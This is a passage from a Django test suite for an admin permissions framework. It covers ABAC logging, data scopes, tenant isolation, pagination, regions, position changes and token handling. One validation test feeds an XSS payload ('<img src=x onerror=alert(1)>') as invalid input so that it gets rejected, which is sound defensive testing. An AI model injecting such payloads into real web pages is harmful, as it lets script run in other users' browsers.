        self.assertTrue(all(size <= ABAC_HIT_LOG_MAXLEN for size in observed))
        for hit in get_abac_hit_log():
            self.assertNotIn('polluted', hit['context'])
            self.assertNotIn('polluted', hit['matched_rules'])

    def test_concurrent_clear_with_writes_keeps_log_bounded(self):
        """并发清/写/读不抛异常，最终日志清空且不超过上限。"""
        from concurrent.futures import ThreadPoolExecutor
        from threading import Barrier

        from .abac import (
            ABAC_HIT_LOG_MAXLEN, clear_abac_hit_log, get_abac_hit_log,
            record_abac_hit,
        )

        workers, per_worker = 8, 50
        barrier = Barrier(workers)

        def task(index):
            barrier.wait(timeout=15)
            for step in range(per_worker):
                if index % 3 == 0:
                    record_abac_hit('mixed-%s-%s' % (index, step))
                elif index % 3 == 1:
                    clear_abac_hit_log()
                else:
                    snapshot = get_abac_hit_log()
                    if snapshot:
                        snapshot[0]['expression'] = 'mutated'
            return index

        with ThreadPoolExecutor(max_workers=workers) as pool:
            done = list(pool.map(task, range(workers)))

        self.assertEqual(len(done), workers)
        hits = get_abac_hit_log()
        self.assertLessEqual(len(hits), ABAC_HIT_LOG_MAXLEN)
        self.assertEqual(clear_abac_hit_log(), len(hits))
        self.assertEqual(get_abac_hit_log(), [])


class I18nCoverageTests(SimpleTestCase):

    def test_layui_switch_text_is_translated(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/js/common.js').read_text(encoding='utf-8')
        self.assertIn("'lay-text': true", source)

    def test_template_keys_exist_in_both_languages(self):
        root = Path(__file__).resolve().parents[2]
        i18n_path = root / 'django_layuix/static/layui/js/i18n.js'
        source = i18n_path.read_text(encoding='utf-8')

        dictionaries = {'zh': set(), 'en': set()}
        current = None
        key_pattern = re.compile(r"^\s*'([^']+)'\s*:")
        for line in source.splitlines():
            if line.strip().startswith("'zh-hans': {"):
                current = 'zh'
            elif line.strip().startswith("'en': {"):
                current = 'en'
                continue
            if line.strip().startswith("'zh-hans': {"):
                continue
            match = key_pattern.match(line)
            if current and match:
                dictionaries[current].add(match.group(1))

        used_keys = set()
        html_roots = [
            root / 'django_layuix/static/layui/pages',
            root / 'django_layuix/templates/admin',
            root / 'example/permission_demo/static',
            root / 'example/store/static',
        ]
        for html_root in html_roots:
            if not html_root.exists():
                continue
            for path in html_root.rglob('*.html'):
                html = path.read_text(encoding='utf-8')
                used_keys.update(re.findall(r"\bt\(\s*['\"]([^'\"]+)['\"]", html))
                used_keys.update(re.findall(r'data-i18n=["\']([^"\']+)["\']', html))

        js_files = [
            root / 'django_layuix/static/layui/js/common.js',
            root / 'django_layuix/static/layui/js/i18n.js',
        ]
        js_files.extend((root / 'django_layuix/static/sdk').rglob('*.js'))
        for js_path in js_files:
            if not js_path.exists():
                continue
            js = js_path.read_text(encoding='utf-8')
            js = '\n'.join(
                line for line in js.splitlines()
                if not line.lstrip().startswith(('*', '//'))
            )
            used_keys.update(re.findall(r"\bt\(\s*['\"]([^'\"]+)['\"]", js))

        missing = sorted(
            key for key in used_keys
            if key not in dictionaries['zh'] or key not in dictionaries['en']
        )
        self.assertEqual(missing, [])
        self.assertEqual(dictionaries['zh'], dictionaries['en'])


class RuntimeGovernanceTests(TestCase):
    """验证 ABAC、数据范围与统一约束视图的完整链路。"""

    def setUp(self):
        User = get_user_model()
        self.admin = User.objects.create_superuser(
            username='gov_admin', email='gov_admin@example.com', password='pass12345'
        )
        force_login_with_token(self.client, self.admin)

    def test_abac_row_policy_filters_builtin_queryset(self):
        from .abac import filter_queryset
        from .models import AbacPolicy

        User = get_user_model()
        blocked = User.objects.create_user(username='gov_blocked', password='pass12345')
        allowed = User.objects.create_user(username='gov_allowed', password='pass12345')
        AbacPolicy.objects.create(
            name='blocked user', resource='rbac.User', action='view',
            effect='deny', expression="user.username == 'gov_blocked'", priority=1,
        )
        rows = filter_queryset(User.objects.all(), blocked, 'view', 'rbac.User')
        self.assertEqual(list(rows.values_list('pk', flat=True)), [])
        rows = filter_queryset(User.objects.all(), allowed, 'view', 'rbac.User')
        self.assertIn(allowed.pk, list(rows.values_list('pk', flat=True)))

    def test_row_level_expression_is_not_treated_as_global_gate(self):
        from .abac import apply_runtime_policies
        from .models import AbacPolicy

        User = get_user_model()
        viewer = User.objects.create_user(username='gov_viewer', password='pass12345')
        User.objects.create_user(username='gov_hidden', password='pass12345')
        AbacPolicy.objects.create(
            name='hide by username', resource='rbac.User', action='*',
            effect='deny', expression="resource.username == 'gov_hidden'", priority=1,
        )
        request = RequestFactory().get('/admin/api/rbac/users/')
        request.user = viewer
        rows, decision = apply_runtime_policies(
            User.objects.all(), request, 'rbac.User', 'view'
        )
        self.assertTrue(decision.allowed)
        self.assertNotIn(
            'gov_hidden', list(rows.values_list('username', flat=True))
        )
        _, create_decision = apply_runtime_policies(
            None, request, 'rbac.User', 'add'
        )
        self.assertTrue(create_decision.allowed)

    def test_scope_binding_filters_builtin_queryset(self):
        from .scopes import apply_scope_filter
        from .models import ScopeNode

        User = get_user_model()
        east = Department.objects.create(name='华东', code='gov-east')
        west = Department.objects.create(name='华北', code='gov-west')
        in_scope = User.objects.create_user(
            username='gov_scope_in', password='pass12345', department=east,
        )
        User.objects.create_user(
            username='gov_scope_out', password='pass12345', department=west,
        )
        ScopeNode.objects.create(code='gov-east', name='华东', is_active=True)
        role = Role.objects.create(name='华东角色', code='gov_east_role', scope_node='gov-east')
        in_scope.roles.add(role)

        rows = apply_scope_filter(User.objects.all(), in_scope, 'rbac.User')
        self.assertEqual(list(rows.values_list('pk', flat=True)), [in_scope.pk])

    def test_scope_bindings_endpoint_persists_resource_field(self):
        response = self.client.post('/admin/api/rbac/scope-bindings/', {
            'bindings': {'rbac.Department': 'code'}
        }, content_type='application/json')
        self.assertEqual(response.status_code, 200)
        self.assertEqual(SystemConfig.objects.get(key='rbac_scope_fields').value, '{"rbac.Department": "code"}')
        data = self.client.get('/admin/api/rbac/scope-bindings/').json()['data']
        self.assertEqual(data['bindings']['rbac.Department'], 'code')

    def test_unified_constraint_view_endpoints(self):
        listing = self.client.get('/admin/api/rbac/constraints/').json()
        self.assertEqual(listing['code'], 200)
        self.assertIn('summary', listing['data'])
        self.assertIn('role_quotas', listing['data'])

        limits = self.client.post('/admin/api/rbac/constraints/limits/', {
            'max_roles_per_user': 3,
            'prerequisite_strategy': 'reject',
            'dsd_strategy': 'explicit',
        }, content_type='application/json')
        self.assertEqual(limits.status_code, 200)
        self.assertEqual(SystemConfig.objects.get(key='rbac_max_roles_per_user').value, '3')

        created = self.client.post('/admin/api/rbac/constraints/mutex/', {
            'name': 'gov-mutex', 'kind': 'ssd', 'role_ids': [],
            'permission_ids': [], 'description': 'test',
        }, content_type='application/json')
        self.assertEqual(created.status_code, 400)

        first = Role.objects.create(name='约束角色A', code='gov_mutex_a')
        second = Role.objects.create(name='约束角色B', code='gov_mutex_b')
        created = self.client.post('/admin/api/rbac/constraints/mutex/', {
            'name': 'gov-mutex', 'kind': 'dsd',
            'role_ids': [first.pk, second.pk],
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        group_id = created.json()['data']['id']

        updated = self.client.put(
            '/admin/api/rbac/constraints/mutex/%s/' % group_id,
            {'name': 'gov-mutex-2', 'kind': 'ssd'}, content_type='application/json',
        )
        self.assertEqual(updated.status_code, 200)
        preview = self.client.post('/admin/api/rbac/constraints/preview/', {
            'role_ids': [first.pk, second.pk],
        }, content_type='application/json')
        self.assertEqual(preview.status_code, 200)
        self.assertFalse(preview.json()['data']['allowed'])

        deleted = self.client.delete('/admin/api/rbac/constraints/mutex/%s/' % group_id)
        self.assertEqual(deleted.status_code, 200)

    def test_profile_avatar_upload_sends_bearer_token(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/profile.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn(
            "xhr.setRequestHeader('Authorization', 'Bearer ' + token)",
            source,
        )

    def test_apply_custom_theme_vars_does_not_require_global_jquery(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('$(\'iframe[id^="iframe_"]\')', common)
        self.assertIn('document.querySelectorAll(\'iframe[id^="iframe_"]\')', common)

    def test_pagination_config_is_centralized(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('var STANDARD_TABLE_PAGE', common)
        self.assertIn('function getStandardTablePage', common)
        self.assertIn('limit: 10,', common)
        self.assertIn('limits: [10, 20, 30, 50, 100]', common)

        pages = root / 'django_layuix/static/layui/pages'
        special_pages = {'menu.html', 'server.html'}
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            self.assertNotIn('limits: [', source)
            self.assertNotIn("layout: ['count'", source)
            if 'page: false' in source:
                self.assertIn(page.name, special_pages)

    def test_all_list_endpoints_use_server_pagination(self):
        endpoints = [
            '/admin/api/rbac/departments/?page=1&page_size=1',
            '/admin/api/rbac/positions/?page=1&page_size=1',
            '/admin/api/rbac/member-levels/?page=1&page_size=1',
            '/admin/api/rbac/configs/?page=1&page_size=1',
            '/admin/api/ai/config/list/?page=1&page_size=1',
        ]
        for url in endpoints:
            response = self.client.get(url)
            self.assertEqual(response.status_code, 200, url)
            payload = response.json()['data']
            self.assertIn('list', payload, url)
            self.assertIn('total', payload, url)
            self.assertIn('page', payload, url)
            self.assertIn('page_size', payload, url)
            self.assertEqual(payload['page'], 1, url)
            self.assertEqual(payload['page_size'], 1, url)
            self.assertLessEqual(len(payload['list']), 1, url)

    def test_global_control_standard_exists(self):
        root = Path(__file__).resolve().parents[2]
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('--control-height: 36px', css)
        self.assertIn('--control-radius: 8px', css)
        self.assertIn('.control-exempt', css)
        self.assertIn('data-control-exempt', css)

    def test_user_update_without_position_start_date_keeps_existing_value(self):
        from datetime import date
        from django.contrib.auth import get_user_model
        User = get_user_model()
        user = User.objects.create_user(
            username='date_keep', password='pass12345',
            position_start_date=date(2026, 12, 1),
        )
        response = self.client.put(
            '/admin/api/rbac/users/%s/update/' % user.pk,
            {'email': 'date_keep@example.com'},
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        user.refresh_from_db()
        self.assertEqual(user.position_start_date, date(2026, 12, 1))

    def test_batch_task_update_validates_payload(self):
        url = '/admin/api/rbac/batch-tasks/update/'
        invalid_payloads = [
            {'task_key': '<img src=x onerror=alert(1)>', 'name': 'x'},
            {'task_key': 'valid', 'name': 'x', 'status': 'unknown'},
            {'task_key': 'valid', 'name': 'x', 'total': 'not-a-number'},
            {'task_key': 'valid', 'name': 'x', 'total': 10, 'percent': 120},
            {'task_key': 'valid', 'name': 'x', 'total': 1, 'completed': 2},
        ]
        for payload in invalid_payloads:
            with self.subTest(payload=payload):
                response = self.client.post(url, payload, content_type='application/json')
                self.assertEqual(response.status_code, 400)

    def test_region_list_supports_server_side_exclusion(self):
        from .models import Region
        keep = Region.objects.create(name='保留省', code='110000', level=1)
        excluded = Region.objects.create(name='排除省', code='120000', level=1)
        child = Region.objects.create(name='排除市', code='120100', level=2)
        response = self.client.get(
            '/admin/api/rbac/regions/?page=1&page_size=50'
            '&exclude_id=%s&exclude_prefix=120' % excluded.pk
        )
        self.assertEqual(response.status_code, 200)
        ids = [row['id'] for row in response.json()['data']['list']]
        self.assertIn(keep.pk, ids)
        self.assertNotIn(excluded.pk, ids)
        self.assertNotIn(child.pk, ids)

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_batch_tasks_are_tenant_isolated(self):
        from .models import BatchTask, Tenant, TenantMembership
        tenant_a = Tenant.objects.create(name='租户A', code='tenant-a')
        tenant_b = Tenant.objects.create(name='租户B', code='tenant-b')
        TenantMembership.objects.create(
            tenant=tenant_a, user=self.admin, is_default=True, status=True,
        )
        TenantMembership.objects.create(
            tenant=tenant_b, user=self.admin, status=True,
        )
        session = self.client.session
        session['layuix_active_tenant_id'] = tenant_a.pk
        session.save()

        created = self.client.post('/admin/api/rbac/batch-tasks/update/', {
            'task_key': 'shared-key', 'name': 'A任务', 'status': 'running',
            'total': 10, 'completed': 1,
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        self.assertEqual(BatchTask.objects.count(), 1)
        self.assertEqual(BatchTask.objects.first().tenant_id, tenant_a.pk)
        self.assertEqual(
            BatchTask.objects.get(tenant_id=tenant_a.pk).tenant_key, 't:%s' % tenant_a.pk,
        )

        listed = self.client.get('/admin/api/rbac/batch-tasks/').json()['data']['list']
        self.assertEqual(len(listed), 1)
        self.assertEqual(listed[0]['name'], 'A任务')

        session = self.client.session
        session['layuix_active_tenant_id'] = tenant_b.pk
        session.save()
        listed = self.client.get('/admin/api/rbac/batch-tasks/').json()['data']['list']
        self.assertEqual(listed, [])

        created_b = self.client.post('/admin/api/rbac/batch-tasks/update/', {
            'task_key': 'shared-key', 'name': 'B任务', 'status': 'pending',
            'total': 5, 'completed': 0,
        }, content_type='application/json')
        self.assertEqual(created_b.status_code, 200)
        self.assertEqual(BatchTask.objects.count(), 2)
        self.assertEqual(
            set(BatchTask.objects.values_list('tenant_id', flat=True)),
            {tenant_a.pk, tenant_b.pk},
        )
        self.assertEqual(
            set(BatchTask.objects.values_list('tenant_key', flat=True)),
            {'t:%s' % tenant_a.pk, 't:%s' % tenant_b.pk},
        )
        self.assertEqual(BatchTask.objects.get(tenant_id=tenant_b.pk).name, 'B任务')

    def test_batch_task_summary_uses_all_rows_not_first_page(self):
        from .models import BatchTask

        BatchTask.objects.create(
            task_key='summary-success', name='成功任务', status='success',
            total=10, completed=10, percent=100,
        )
        BatchTask.objects.create(
            task_key='summary-running', name='进行中任务', status='running',
            total=10, completed=5, percent=50,
        )
        BatchTask.objects.create(
            task_key='summary-failed', name='失败任务', status='failed',
            total=10, completed=2, percent=20,
        )
        response = self.client.get('/admin/api/rbac/batch-tasks/summary/')
        self.assertEqual(response.status_code, 200, response.content)
        data = response.json()['data']
        self.assertEqual(data['total'], 3)
        self.assertEqual(data['counts']['success'], 1)
        self.assertEqual(data['counts']['running'], 1)
        self.assertEqual(data['counts']['failed'], 1)
        self.assertEqual(data['success_rate'], 33)
        self.assertEqual(data['avg_progress'], 56)
        self.assertEqual(len(data['ranking']), 3)
        self.assertEqual(data['ranking'][0]['name'], '成功任务')

    def _grant_message_view(self, user):
        """给普通用户授予 message:view，复用 RBAC 的菜单-角色授权链路。"""
        menu = Menu.objects.create(
            name='消息查看', menu_type=2, status=True, permission='message:view',
        )
        role = Role.objects.create(name='消息查看角色', code='message_viewer')
        role.menus.add(menu)
        user.roles.add(role)
        return role

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=True)
    def test_message_channels_require_active_tenant_membership(self):
        from .enterprise import TENANT_SESSION_KEY, get_active_tenant_id
        from .models import MessageChannel, Tenant, TenantMembership

        tenant = Tenant.objects.create(name='隔离租户', code='isolated-tenant', status=True)
        MessageChannel.objects.create(
            name='租户私有渠道', code='isolation_channel', tenant=tenant,
            channel_type='webhook', config={'url': 'https://example.com/hook'}, enabled=True,
        )
        User = get_user_model()
        user = User.objects.create_user(username='tenantless', password='pass12345')
        self._grant_message_view(user)
        self.assertTrue(has_permission(user, 'message:view'))
        self.assertIsNone(get_active_tenant_id(user=user))
        self.assertEqual(TenantMembership.objects.filter(user=user).count(), 0)

        # 会话与令牌声明中的 tenant_id 都先经 can_access_tenant 校验。
        user._layui_tenant_id = tenant.pk
        request = RequestFactory().get('/')
        request.user = user
        request.session = {TENANT_SESSION_KEY: tenant.pk}
        self.assertIsNone(get_active_tenant_id(request=request, user=user))

        force_login_with_token(self.client, user)
        response = self.client.get('/admin/api/rbac/message/channels/')
        self.assertEqual(response.status_code, 403)
        self.assertNotIn('isolation_channel', response.content.decode('utf-8'))

        # 会话伪造 tenant_id 也必须经 can_access_tenant 校验，不允许越权读取。
        session = self.client.session
        session['layuix_active_tenant_id'] = tenant.pk
        session.save()
        response = self.client.get('/admin/api/rbac/message/channels/')
        self.assertEqual(response.status_code, 403)
        self.assertNotIn('租户私有渠道', response.content.decode('utf-8'))

    @override_settings(LAYUIX_ENABLE_MULTI_TENANT=False)
    def test_message_channels_allow_global_channel_in_single_tenant_mode(self):
        from .models import MessageChannel

        MessageChannel.objects.create(
            name='全局渠道', code='global_channel', tenant=None,
            channel_type='webhook', config={'url': 'https://example.com/hook'}, enabled=True,
        )
        User = get_user_model()
        user = User.objects.create_user(username='single_tenant_viewer', password='pass12345')
        self._grant_message_view(user)
        force_login_with_token(self.client, user)

        response = self.client.get('/admin/api/rbac/message/channels/')
        self.assertEqual(response.status_code, 200)
        codes = [row['code'] for row in response.json()['data']['list']]
        self.assertIn('global_channel', codes)

    def test_batch_task_update_upserts_by_scope_key_in_single_tenant_mode(self):
        from django.db import IntegrityError, transaction
        from .models import BatchTask

        url = '/admin/api/rbac/batch-tasks/update/'
        first = self.client.post(url, {
            'task_key': 'upsert-key', 'name': '第一次', 'status': 'running',
            'total': 10, 'completed': 1,
        }, content_type='application/json')
        self.assertEqual(first.status_code, 200)
        second = self.client.post(url, {
            'task_key': 'upsert-key', 'name': '第二次', 'status': 'success',
            'total': 10, 'completed': 10,
        }, content_type='application/json')
        self.assertEqual(second.status_code, 200)

        self.assertEqual(BatchTask.objects.count(), 1)
        row = BatchTask.objects.get(task_key='upsert-key')
        self.assertEqual(row.tenant_key, '')
        self.assertEqual(row.name, '第二次')
        self.assertEqual(row.status, 'success')
        self.assertEqual(row.percent, 100)

        # 绕过视图 upsert 后，唯一约束仍在数据库层拒绝同一租户内的重复 task_key。
        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                BatchTask.objects.create(task_key='upsert-key', name='重复写入')

    def test_region_tree_endpoint_returns_limited_tree(self):
        response = self.client.get('/admin/api/rbac/regions/tree/')
        self.assertEqual(response.status_code, 200)
        payload = response.json()['data']
        self.assertIn('list', payload)
        self.assertIsInstance(payload['list'], list)
        self.assertLessEqual(len(payload['list']), 40)

    def test_position_assignment_export(self):
        from django.contrib.auth import get_user_model
        from django.utils import timezone
        from .models import Position, PositionAssignment

        admin = get_user_model().objects.create_superuser(
            username='position_export_admin', password='pass12345'
        )
        position = Position.objects.create(name='导出岗位', code='EXPORT-POS')
        PositionAssignment.objects.create(
            user=admin,
            position=position,
            position_name=position.name,
            is_primary=True,
            start_date=timezone.localdate(),
            changed_by=admin,
            change_reason='导出测试',
        )
        force_login_with_token(self.client, admin)

        response = self.client.get(
            '/admin/api/rbac/position-assignments/export/?format=csv&user_id=%s' % admin.pk
        )
        self.assertEqual(response.status_code, 200)
        self.assertIn('text/csv', response['Content-Type'])
        self.assertIn('导出岗位', response.content.decode('utf-8-sig'))

        xlsx = self.client.get(
            '/admin/api/rbac/position-assignments/export/?format=xlsx&user_id=%s' % admin.pk
        )
        self.assertEqual(xlsx.status_code, 200)
        self.assertIn('spreadsheetml', xlsx['Content-Type'])

    def test_region_tree_table_returns_ancestors(self):
        from django.contrib.auth import get_user_model
        from .models import Region

        admin = get_user_model().objects.create_superuser(
            username='region_tree_admin', password='pass12345'
        )
        province = Region.objects.create(
            name='测试省', code='990000', level=1, status=True
        )
        city = Region.objects.create(
            name='测试市', code='990100', level=2, parent=province, status=True
        )
        district = Region.objects.create(
            name='测试区', code='990101', level=3, parent=city, status=True
        )
        street = Region.objects.create(
            name='测试街道', code='990101001', level=4, parent=district, status=True
        )
        force_login_with_token(self.client, admin)

        response = self.client.get(
            '/admin/api/rbac/regions/?level=4&page=1&page_size=10'
        )
        self.assertEqual(response.status_code, 200)
        payload = response.json()['data']
        self.assertTrue(any(row['id'] == street.pk for row in payload['list']))
        ancestor_ids = {row['id'] for row in payload['ancestors']}
        self.assertIn(province.pk, ancestor_ids)
        self.assertIn(city.pk, ancestor_ids)
        self.assertIn(district.pk, ancestor_ids)

        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/region.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'treeTable'", page)
        self.assertIn('isSimpleData: true', page)
        self.assertIn('res.data.ancestors', page)

    def test_region_scope_breadcrumb_direct_mode_and_parent_column(self):
        from django.contrib.auth import get_user_model
        from .models import Region

        admin = get_user_model().objects.create_superuser(
            username='region_scope_admin', password='pass12345'
        )
        province = Region.objects.create(
            name='面包屑省', code='991000', level=1, status=True
        )
        city = Region.objects.create(
            name='面包屑市', code='991100', level=2, parent=province, status=True
        )
        district = Region.objects.create(
            name='面包屑区', code='991101', level=3, parent=city, status=True
        )
        force_login_with_token(self.client, admin)

        inclusive = self.client.get(
            '/admin/api/rbac/regions/?node_id=%s&page=1&page_size=50' % province.pk
        ).json()['data']
        inclusive_ids = {row['id'] for row in inclusive['list']}
        self.assertIn(province.pk, inclusive_ids)
        self.assertIn(city.pk, inclusive_ids)
        self.assertIn(district.pk, inclusive_ids)
        city_row = next(row for row in inclusive['list'] if row['id'] == city.pk)
        self.assertEqual(city_row['parent_name'], province.name)

        direct = self.client.get(
            '/admin/api/rbac/regions/?node_id=%s&only_direct=1&page=1&page_size=50' % province.pk
        ).json()['data']
        direct_ids = {row['id'] for row in direct['list']}
        self.assertIn(city.pk, direct_ids)
        self.assertNotIn(province.pk, direct_ids)
        self.assertNotIn(district.pk, direct_ids)

        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/region.html').read_text(
            encoding='utf-8-sig'
        )
        for marker in (
            'regionScopeTitle', 'scope-crumb', 'regionScopeMode',
            "field: 'parent_name'", 'only_direct',
        ):
            self.assertIn(marker, page)
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        for marker in (
            "'data.parentName': '上级名称'",
            "'data.includeDescendants': '包含下级'",
            "'data.directOnly': '仅直接下级'",
            "'data.includeDescendants': 'Include descendants'",
        ):
            self.assertIn(marker, i18n)

    def test_region_scope_uses_parent_hierarchy_not_code_prefix(self):
        from django.contrib.auth import get_user_model
        from .models import Region

        admin = get_user_model().objects.create_superuser(
            username='region_hierarchy_admin', password='pass12345'
        )
        province = Region.objects.create(
            name='层级省', code='995000', level=1, status=True
        )
        city = Region.objects.create(
            name='层级市', code='995100', level=2, parent=province, status=True
        )
        district = Region.objects.create(
            name='编码不一致区', code='999999', level=3, parent=city, status=True
        )
        other = Region.objects.create(
            name='其他市', code='995200', level=2, parent=province, status=True
        )
        force_login_with_token(self.client, admin)

        response = self.client.get(
            '/admin/api/rbac/regions/?node_id=%s&page=1&page_size=50' % city.pk
        )
        self.assertEqual(response.status_code, 200)
        ids = {row['id'] for row in response.json()['data']['list']}
        self.assertIn(city.pk, ids)
        self.assertIn(district.pk, ids)
        self.assertNotIn(province.pk, ids)
        self.assertNotIn(other.pk, ids)

    def test_job_level_entity_and_position_relation(self):
        from django.contrib.auth import get_user_model
        from .models import JobLevel, Position

        admin = get_user_model().objects.create_superuser(
            username='job_level_admin', password='pass12345'
        )
        force_login_with_token(self.client, admin)

        created = self.client.post('/admin/api/rbac/job-levels/create/', {
            'name': '高级工程师', 'code': 'JOB-SENIOR', 'level_order': 5,
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        job_level_id = created.json()['data']['id']

        position = self.client.post('/admin/api/rbac/positions/create/', {
            'name': '架构师', 'code': 'ARCHITECT', 'job_level_id': job_level_id,
        }, content_type='application/json')
        self.assertEqual(position.status_code, 200)
        target = Position.objects.get(code='ARCHITECT')
        self.assertEqual(target.job_level_id, job_level_id)

        listed = self.client.get('/admin/api/rbac/job-levels/')
        self.assertEqual(listed.status_code, 200)
        self.assertTrue(any(
            row['code'] == 'JOB-SENIOR'
            for row in listed.json()['data']['list']
        ))

        self.assertEqual(JobLevel.objects.count(), 1)

    def test_position_change_flow(self):
        import tempfile
        from django.contrib.auth import get_user_model
        from django.core.files.uploadedfile import SimpleUploadedFile
        from django.test import override_settings
        from .models import Position, PositionAssignment, PositionChangeRequest

        admin = get_user_model().objects.create_superuser(
            username='position_change_admin', password='pass12345'
        )
        admin.nickname = '审批管理员'
        admin.save(update_fields=['nickname'])
        target = Position.objects.create(name='测试主管', code='TEST-MGR')
        force_login_with_token(self.client, admin)

        created = self.client.post('/admin/api/rbac/position-changes/', {
            'user_id': admin.pk,
            'target_position_id': target.pk,
            'effective_date': '2026-12-01',
            'reason': '测试调岗',
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        request_id = created.json()['data']['id']

        with override_settings(MEDIA_ROOT=tempfile.mkdtemp()):
            upload = self.client.post(
                '/admin/api/rbac/position-changes/%s/attachments/' % request_id,
                {'file': SimpleUploadedFile('proof.txt', b'proof')},
            )
            self.assertEqual(upload.status_code, 200)

        listed = self.client.get('/admin/api/rbac/position-changes/list/?status=0')
        self.assertEqual(listed.status_code, 200)
        row = listed.json()['data']['list'][0]
        self.assertEqual(row['target_position_name'], '测试主管')
        self.assertEqual(len(row['attachments']), 1)

        approved = self.client.post(
            '/admin/api/rbac/position-changes/%s/approve/' % request_id,
            {}, content_type='application/json',
        )
        self.assertEqual(approved.status_code, 200)
        item = PositionChangeRequest.objects.get(pk=request_id)
        admin.refresh_from_db()
        self.assertEqual(item.status, PositionChangeRequest.STATUS_APPROVED)
        self.assertEqual(admin.position_id, target.pk)
        self.assertTrue(PositionAssignment.objects.filter(
            user=admin, position=target, is_primary=True
        ).exists())

        approved_list = self.client.get(
            '/admin/api/rbac/position-changes/list/?status=1&page_size=100'
        ).json()['data']['list']
        self.assertIn(
            request_id, [row['id'] for row in approved_list],
            '审批通过的记录未出现在列表首页',
        )
        approved_row = next(
            row for row in approved_list if row['id'] == request_id
        )
        self.assertEqual(approved_row['creator_name'], admin.username)
        self.assertEqual(approved_row['approver_username'], admin.username)
        self.assertEqual(approved_row['approver_name'], admin.username)
        self.assertEqual(approved_row['approver_display'], '审批管理员')

    def test_expired_token_cleanup_command(self):
        from io import StringIO
        from django.contrib.auth import get_user_model
        from django.core.management import call_command
        from django.utils import timezone
        from datetime import timedelta
        from .models import AuthToken

        user = get_user_model().objects.create_user(
            username='token_cleanup_user', password='pass12345'
        )
        for index in range(2):
            AuthToken.objects.create(
                user=user,
                jti='cleanup-%s' % index,
                issued_at=timezone.now() - timedelta(days=2),
                expires_at=timezone.now() - timedelta(days=1),
            )

        out = StringIO()
        call_command('cleanup_expired_tokens', dry_run=True, stdout=out)
        self.assertIn('dry-run: expired tokens: 2', out.getvalue())
        self.assertEqual(AuthToken.objects.filter(user=user).count(), 2)

        out = StringIO()
        call_command('cleanup_expired_tokens', batch_size=1, stdout=out)
        self.assertIn('expired tokens: 1', out.getvalue())
        self.assertEqual(AuthToken.objects.filter(user=user).count(), 1)

        from django_layuix.integrations.celery import CLEANUP_TOKEN_BEAT_SCHEDULE, cleanup_expired_tokens_task

        self.assertTrue(callable(cleanup_expired_tokens_task))
        self.assertIn('django-layuix-cleanup-expired-tokens', CLEANUP_TOKEN_BEAT_SCHEDULE)

    def test_device_token_management(self):
        root = Path(__file__).resolve().parents[2]
        from django.contrib.auth import get_user_model
        from django.test import RequestFactory
        from .models import AuthToken
        from .token_auth import generate_token

        user = get_user_model().objects.create_superuser(
            username='token_device_user', password='pass12345'
        )
        request = RequestFactory().post(
            '/', HTTP_X_DEVICE_ID='TestDevice',
            HTTP_USER_AGENT='Mozilla/5.0 (Windows NT 10.0)',
        )
        token = generate_token(user, request=request)
        self.client.force_login(user)
        self.client.defaults['HTTP_AUTHORIZATION'] = 'Bearer ' + token

        response = self.client.get('/admin/api/rbac/tokens/')
        self.assertEqual(response.status_code, 200)
        payload = response.json()['data']
        self.assertTrue(any(row['device'] == 'TestDevice' for row in payload['list']))

        record = AuthToken.objects.filter(user=user, device='TestDevice').first()
        self.assertIsNotNone(record)
        revoke = self.client.post('/admin/api/rbac/tokens/%s/revoke/' % record.pk)
        self.assertEqual(revoke.status_code, 200)
        record.refresh_from_db()
        self.assertEqual(record.status, 0)

        page = (root / 'django_layuix/static/layui/pages/token.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("url: '/admin/api/rbac/tokens/'", page)
        self.assertIn('lay-event="revoke"', page)
        self.assertIn('is_current', page)
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'/static/layui/pages/token.html': 'token:view'", common_js)

    def test_expired_token_shows_expired_status(self):
        """过期但未撤销的令牌必须显示"已过期"，不再误报"有效"。"""
        from datetime import timedelta
        from django.utils import timezone
        from .models import AuthToken

        now = timezone.now()
        expired = AuthToken.objects.create(
            user=self.admin, jti='expired-jti', issued_at=now - timedelta(days=2),
            expires_at=now - timedelta(days=1), status=1,
        )
        active = AuthToken.objects.create(
            user=self.admin, jti='active-jti', issued_at=now,
            expires_at=now + timedelta(days=1), status=1,
        )
        response = self.client.get('/admin/api/rbac/tokens/')
        self.assertEqual(response.status_code, 200)
        rows = {r['jti']: r for r in response.json()['data']['list']}
        self.assertEqual(rows[expired.jti]['display_status'], 2)
        self.assertEqual(rows[expired.jti]['status_label'], '已过期')
        self.assertTrue(rows[expired.jti]['is_expired'])
        self.assertEqual(rows[active.jti]['display_status'], 1)

        # 筛选：有效不含过期令牌，已过期只含过期未撤销令牌
        only_active = self.client.get('/admin/api/rbac/tokens/?status=1')
        self.assertNotIn(expired.jti, [r['jti'] for r in only_active.json()['data']['list']])
        only_expired = self.client.get('/admin/api/rbac/tokens/?status=2')
        self.assertEqual([r['jti'] for r in only_expired.json()['data']['list']], [expired.jti])

        page = (Path(__file__).resolve().parents[2]
                / 'django_layuix/static/layui/pages/token.html').read_text(encoding='utf-8-sig')
